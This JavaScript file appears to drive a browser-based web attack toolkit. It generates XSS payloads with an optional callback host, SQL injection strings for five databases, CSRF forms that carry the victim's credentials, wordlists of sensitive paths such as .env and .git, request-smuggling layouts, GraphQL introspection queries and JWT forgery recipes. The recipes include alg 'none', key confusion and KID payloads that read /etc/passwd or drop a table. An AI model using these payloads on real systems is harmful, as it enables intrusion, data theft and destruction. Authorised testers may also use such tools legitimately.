(function(){
"use strict";
var $=window._$,esc=window._esc;
// --- XSS Payload Generator (m-xss-gen) ---
var xssPayloads={
 html:[ "<img src=x onerror=alert(1)>","<svg onload=alert(1)>","<body onload=alert(1)>","<iframe src=javascript:alert(1)>","<details open ontoggle=alert(1)>"],
 attr:[ "\" onmouseover=alert(1) x=\"","' onmouseover=alert(1) x='","` onmouseover=alert(1) x=`","\" autofocus onfocus=alert(1) x=\""]
};
function xssGen(){
 var ctx=document.querySelector('input[name="xss-ctx"]:checked');if(!ctx){window._toast("Select a context");return;}
 var lhost=$("xss-lhost").value.trim();var encode=$("xss-encoder")&&$("xss-encoder").checked;var dbl=$("xss-double")&&$("xss-double").checked;
 var pl=xssPayloads[ctx.value]||xssPayloads.html;var lines=["XSS Payloads — "+ctx.value.toUpperCase()+" context",""];
 pl.forEach(function(p){var payload=p;if(lhost)payload=payload.replace(/alert\(1\)/g,"fetch('https://'+location.hostname+'."+lhost+"')");if(encode){try{payload=encodeURIComponent(payload);}catch(e){}}if(dbl){try{payload=encodeURIComponent(encodeURIComponent(payload));}catch(e){}}lines.push("  • "+payload);});
 lines.push("","Callback host: "+(lhost||"none"));
 $("xss-out").textContent=lines.join("\n");
}
var xssCtxInputs=document.querySelectorAll('input[name="xss-ctx"]');xssCtxInputs.forEach(function(i){i.addEventListener("change",xssGen);});
$("xss-encoder")&&$("xss-encoder").addEventListener("change",xssGen);$("xss-double")&&$("xss-double").addEventListener("change",xssGen);$("xss-lhost")&&$("xss-lhost").addEventListener("input",xssGen);
// --- SQL Injection Helper (m-sqli-helper) ---
var sqliTemplates={
 mysql:{error:["' OR 1=1 -- ","\" OR \"1\"=\"1","' UNION SELECT NULL,NULL,-- ","' AND (SELECT * FROM (SELECT(SLEEP(5)))x)-- "],union:["' UNION SELECT {cols}-- ","' UNION SELECT NULL,{cols}-- "],blind:["' AND 1=1 -- ","' AND 1=2 -- "],time:["' AND SLEEP(5)-- ","' OR SLEEP(5)-- "]},
 pg:{error:["' OR 1=1 -- ","' UNION SELECT NULL,NULL-- "],union:["' UNION SELECT {cols}-- "],blind:["' AND 1=1 -- "],time:["' AND pg_sleep(5)-- "]},
 mssql:{error:["' OR 1=1 -- ","' UNION SELECT NULL,NULL-- "],union:["' UNION SELECT {cols}-- "],blind:["' AND 1=1 -- "],time:["' AND WAITFOR DELAY '0:0:5'-- "]},
 oracle:{error:["' OR 1=1 -- ","' UNION SELECT NULL,NULL FROM DUAL-- "],union:["' UNION SELECT {cols} FROM DUAL-- "],blind:["' AND 1=1 -- "],time:["' AND (SELECT * FROM (SELECT(SLEEP(5)))x)-- "]},
 sqlite:{error:["' OR 1=1 -- ","' UNION SELECT NULL,NULL-- "],union:["' UNION SELECT {cols}-- "],blind:["' AND 1=1 -- "],time:["' AND (SELECT randomblob(100000000))-- "]}
};
function sqliGen(){
 var db=document.querySelector('input[name="sqli-db"]:checked');var type=document.querySelector('input[name="sqli-type"]:checked');if(!db||!type){window._toast("Select DB and type");return;}
 var cols=$("sqli-cols").value||"1,2,3";var tbl=$("sqli-tbl").value.trim();
 var tmpls=sqliTemplates[db.value][type.value];var lines=["SQLi Payloads — "+db.value.toUpperCase()+" / "+type.value,""];
 tmpls.forEach(function(t){var p=t.replace("{cols}",cols);if(tbl&&type.value==="union"&&t.includes("{cols}")){p=p.replace("{cols}","(SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='"+tbl+"')");}lines.push("  • "+p);});
 lines.push("","Tip: test with a single quote (') first to confirm injection point.");
 $("sqli-out").textContent=lines.join("\n");
}
var sqliInputs=document.querySelectorAll('input[name="sqli-db"],input[name="sqli-type"]');sqliInputs.forEach(function(i){i.addEventListener("change",sqliGen);});
// --- CSRF Request Forger (m-csrf-forger) ---
function csrfGen(){
 var method=document.querySelector('input[name="csrf-method"]:checked');var url=$("csrf-url").value.trim();var params=$("csrf-params").value.trim();var auto=$("csrf-auto")&&$("csrf-auto").checked;var fetch=$("csrf-fetch")&&$("csrf-fetch").checked;
 if(!url){window._toast("Enter target URL");return;}
 var lines=[];if(fetch){lines.push("fetch('"+url+"',{method:'"+method.value+"',credentials:'include',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'"+esc(params)+"'});");}
 else{lines.push('<form action="'+esc(url)+'" method="'+method.value.toUpperCase()+'"'+(auto?' onload="submit()"':"")+">");var pairs=params.split("&");pairs.forEach(function(p){var kv=p.split("=");lines.push('  <input type="hidden" name="'+esc(kv[0])+'" value="'+esc(kv[1]||"")+'">');});lines.push('  <input type="submit">');lines.push("</form>");}
 $("csrf-out").textContent=lines.join("\n");
}
var csrfInputs=document.querySelectorAll('input[name="csrf-method"]');csrfInputs.forEach(function(i){i.addEventListener("change",csrfGen);});
$("csrf-url")&&$("csrf-url").addEventListener("input",csrfGen);$("csrf-params")&&$("csrf-params").addEventListener("input",csrfGen);$("csrf-auto")&&$("csrf-auto").addEventListener("change",csrfGen);$("csrf-fetch")&&$("csrf-fetch").addEventListener("change",csrfGen);
// --- Directory Wordlist (m-dir-wordlist) ---
var dwLists={
 admin:["admin","administrator","wp-admin","admincp","manage","manager","console","panel","cpanel","webmin"],
 config:["config","configuration",".env",".env.backup","settings","config.php","config.yml","config.json","web.config",".htaccess",".htpasswd"],
 backup:["backup","bak","old","archive","archive.zip","backup.tar.gz","site.zip","www.zip","db.sql","database.sql"],
 git:[".git","/.git/HEAD","/.git/config","/.svn","/.hg"],
 upload:["upload","uploads","files","media","images","img","attachments","downloads"],
 api:["api","api/v1","api/v2","api/v3","rest","graphql","swagger","swagger.json","openapi.json","docs"],
 database:["db.sql","database.sql","dump.sql","backup.sql","mysql.sql","postgres.sql","mongodb.sql"],
 log:["logs","log","access.log","error.log","debug.log","server.log","application.log","php.log"]
};
function dwGen(){
 var list=[];Object.keys(dwLists).forEach(function(k){var cb=$("dw-"+k);if(cb&&cb.checked)list=list.concat(dwLists[k]);});
 var exts=$("dw-exts").value.trim();var prefix=$("dw-prefix").value.trim();var useExt=$("dw-ext")&&$("dw-ext").checked;
 var out=[];list.forEach(function(path){var full=prefix+path;if(useExt&&exts){exts.split(",").forEach(function(e){e=e.trim();if(e)out.push(full+e);});}else{out.push(full);}});
 $("dw-out").textContent=out.join("\n");
}
var dwCbs=document.querySelectorAll('input[id^="dw-"]');dwCbs.forEach(function(i){i.addEventListener("change",dwGen);});
$("dw-exts")&&$("dw-exts").addEventListener("input",dwGen);$("dw-prefix")&&$("dw-prefix").addEventListener("input",dwGen);$("dw-ext")&&$("dw-ext").addEventListener("change",dwGen);
// --- HTTP Request Smuggler (m-request-smuggler) ---
function rsGen(){
 var type=document.querySelector('input[name="rs-type"]:checked');var front=$("rs-front").value.trim();var smuggle=$("rs-smuggle").value.trim();var showCrlf=$("rs-crlf")&&$("rs-crlf").checked;
 if(!front||!smuggle){window._toast("Fill both request fields");return;}
 var lines=["HTTP Request Smuggling — "+(type.value==="clte"?"CL.TE":"TE.CL"),"","Front-end request:","  "+front.replace(/\r?\n/g,"\n  "),"","Smuggled request:","  "+smuggle.replace(/\r?\n/g,"\n  "),""];
 if(type.value==="clte"){lines.push("Technique: CL.TE","Front-end uses Content-Length, back-end uses Transfer-Encoding","Smuggle: "+smuggle);}
 else{lines.push("Technique: TE.CL","Front-end uses Transfer-Encoding, back-end uses Content-Length","Smuggle: "+smuggle);}
 if(showCrlf){lines.push("","Raw (CRLF visible):");lines.push(front.replace(/\n/g,"\r\n"));lines.push(smuggle.replace(/\n/g,"\r\n"));}
 $("rs-out").textContent=lines.join("\n");
}
$("rs-front")&&$("rs-front").addEventListener("input",rsGen);$("rs-smuggle")&&$("rs-smuggle").addEventListener("input",rsGen);$("rs-crlf")&&$("rs-crlf").addEventListener("change",rsGen);var rsTypes=document.querySelectorAll('input[name="rs-type"]');rsTypes.forEach(function(i){i.addEventListener("change",rsGen);});
// --- GraphQL Introspection (m-graphql-introspect) ---
function gqlGen(){
 var type=document.querySelector('input[name="gql-type"]:checked');var tname=$("gql-type").value.trim();var minify=$("gql-minify")&&$("gql-minify").checked;
 var query="";if(type.value==="introspect"){query='{ __schema { queryType { name } mutationType { name } types { name kind fields { name type { name kind ofType { name kind } } } } } }';}
 else if(type.value==="schema"){query='{ __schema { types { name fields { name type { name kind ofType { name kind } } } } } }';}
 else if(type.value==="type"&&tname){query='{ __type(name:"'+tname+'") { name kind fields { name type { name kind ofType { name kind } } } } }';}
 else{window._toast("Enter a type name");return;}
 if(minify){query=query.replace(/\s+/g," ").trim();}
 $("gql-out").textContent=query;
}
var gqlInputs=document.querySelectorAll('input[name="gql-type"]');gqlInputs.forEach(function(i){i.addEventListener("change",gqlGen);});
$("gql-type")&&$("gql-type").addEventListener("input",gqlGen);$("gql-pretty")&&$("gql-pretty").addEventListener("change",gqlGen);$("gql-minify")&&$("gql-minify").addEventListener("change",gqlGen);
// --- JWT Attack Toolkit (m-jwt-attack) ---
function b64u(str){return btoa(str).replace(/\+/g,"-").replace(/\//g,"_").replace(/=+$/g,"");}
function jwaGen(){
 var mode=document.querySelector('input[name="jwa-mode"]:checked');var token=$("jwa-token").value.trim();var secret=$("jwa-secret").value.trim();var admin=$("jwa-admin")&&$("jwa-admin").checked;var noexp=$("jwa-noexp")&&$("jwa-noexp").checked;
 var lines=["JWT Attack — "+mode.value.toUpperCase(),""];
 if(mode.value==="none"){lines.push("Vulnerability: JWT accepts 'none' algorithm",'Forged header: {"alg":"none","typ":"JWT"}','Payload: {"sub":"1234567890","name":"John Doe","admin":true}',"Signature: (empty)","","Forged JWT: <header>.<payload>.");}
 else if(mode.value==="ksconf"){lines.push("Vulnerability: RSA public key used as HMAC secret","Attack: change alg from RS256 to HS256, sign with victim's public key","","Steps:","1. Extract victim's RSA public key PEM","2. Change header alg to HS256","3. Sign HS256 with the public key as HMAC secret","4. Server verifies signature using public key as HMAC key");}
 else if(mode.value==="kid"){lines.push("Vulnerability: KID confusion / SQL injection in KID","","KID payloads:","  • \"../../../etc/passwd\"","  • \"0\" union select","  • \"'; DROP TABLE keys;--\"");}
 lines.push("","If you have a token, paste it above and click the Copy button below to reuse its structure.");
 $("jwa-out").textContent=lines.join("\n");
}
var jwaInputs=document.querySelectorAll('input[name="jwa-mode"]');jwaInputs.forEach(function(i){i.addEventListener("change",jwaGen);});
$("jwa-token")&&$("jwa-token").addEventListener("input",jwaGen);$("jwa-secret")&&$("jwa-secret").addEventListener("input",jwaGen);$("jwa-admin")&&$("jwa-admin").addEventListener("change",jwaGen);$("jwa-noexp")&&$("jwa-noexp").addEventListener("change",jwaGen);
// --- WebSocket Crafter (m-websocket-crafter) ---
function wsGen(){
 var dir=document.querySelector('input[name="ws-dir"]:checked');var payload=$("ws-payload").value.trim();var mask=$("ws-mask")&&$("ws-mask").checked;var fin=$("ws-fin")&&$("ws-fin").checked;var opcode=$("ws-opcode").value||"1";
 if(!payload){window._toast("Enter frame payload");return;}
 var lines=["WebSocket Frame — "+dir.value.toUpperCase(),"","Opcode: "+opcode+" | FIN: "+fin+" | Mask: "+mask,"Payload: "+payload,""];
 var hex=[];for(var i=0;i<payload.length;i++)hex.push(payload.charCodeAt(i).toString(16).padStart(2,"0"));
 lines.push("Frame hex: "+hex.join(" "));
 $("ws-out").textContent=lines.join("\n");
}
var wsDirs=document.querySelectorAll('input[name="ws-dir"]');wsDirs.forEach(function(i){i.addEventListener("change",wsGen);});
$("ws-payload")&&$("ws-payload").addEventListener("input",wsGen);$("ws-mask")&&$("ws-mask").addEventListener("change",wsGen);$("ws-fin")&&$("ws-fin").addEventListener("change",wsGen);$("ws-opcode")&&$("ws-opcode").addEventListener("input",wsGen);
$("ws-raw")&&$("ws-raw").addEventListener("input",function(){var raw=$("ws-raw").value.trim();if(raw){var bytes=raw.split(/\\s+/).map(function(h){return parseInt(h,16);}).filter(function(n){return!isNaN(n);});try{$("ws-out").textContent="Decoded: "+new TextDecoder().decode(new Uint8Array(bytes));}catch(e){$("ws-out").textContent="Invalid hex";}}});$("ws-gen")&&$("ws-gen").addEventListener("click",wsGen);$("sqli-cols")&&$("sqli-cols").addEventListener("input",sqliGen);$("sqli-tbl")&&$("sqli-tbl").addEventListener("input",sqliGen);$("xss-gen")&&$("xss-gen").addEventListener("click",xssGen);$("sqli-gen")&&$("sqli-gen").addEventListener("click",sqliGen);$("csrf-gen")&&$("csrf-gen").addEventListener("click",csrfGen);$("dw-gen")&&$("dw-gen").addEventListener("click",dwGen);$("rs-smug-gen")&&$("rs-smug-gen").addEventListener("click",rsGen);$("gql-gen")&&$("gql-gen").addEventListener("click",gqlGen);$("jwa-gen")&&$("jwa-gen").addEventListener("click",jwaGen);
})();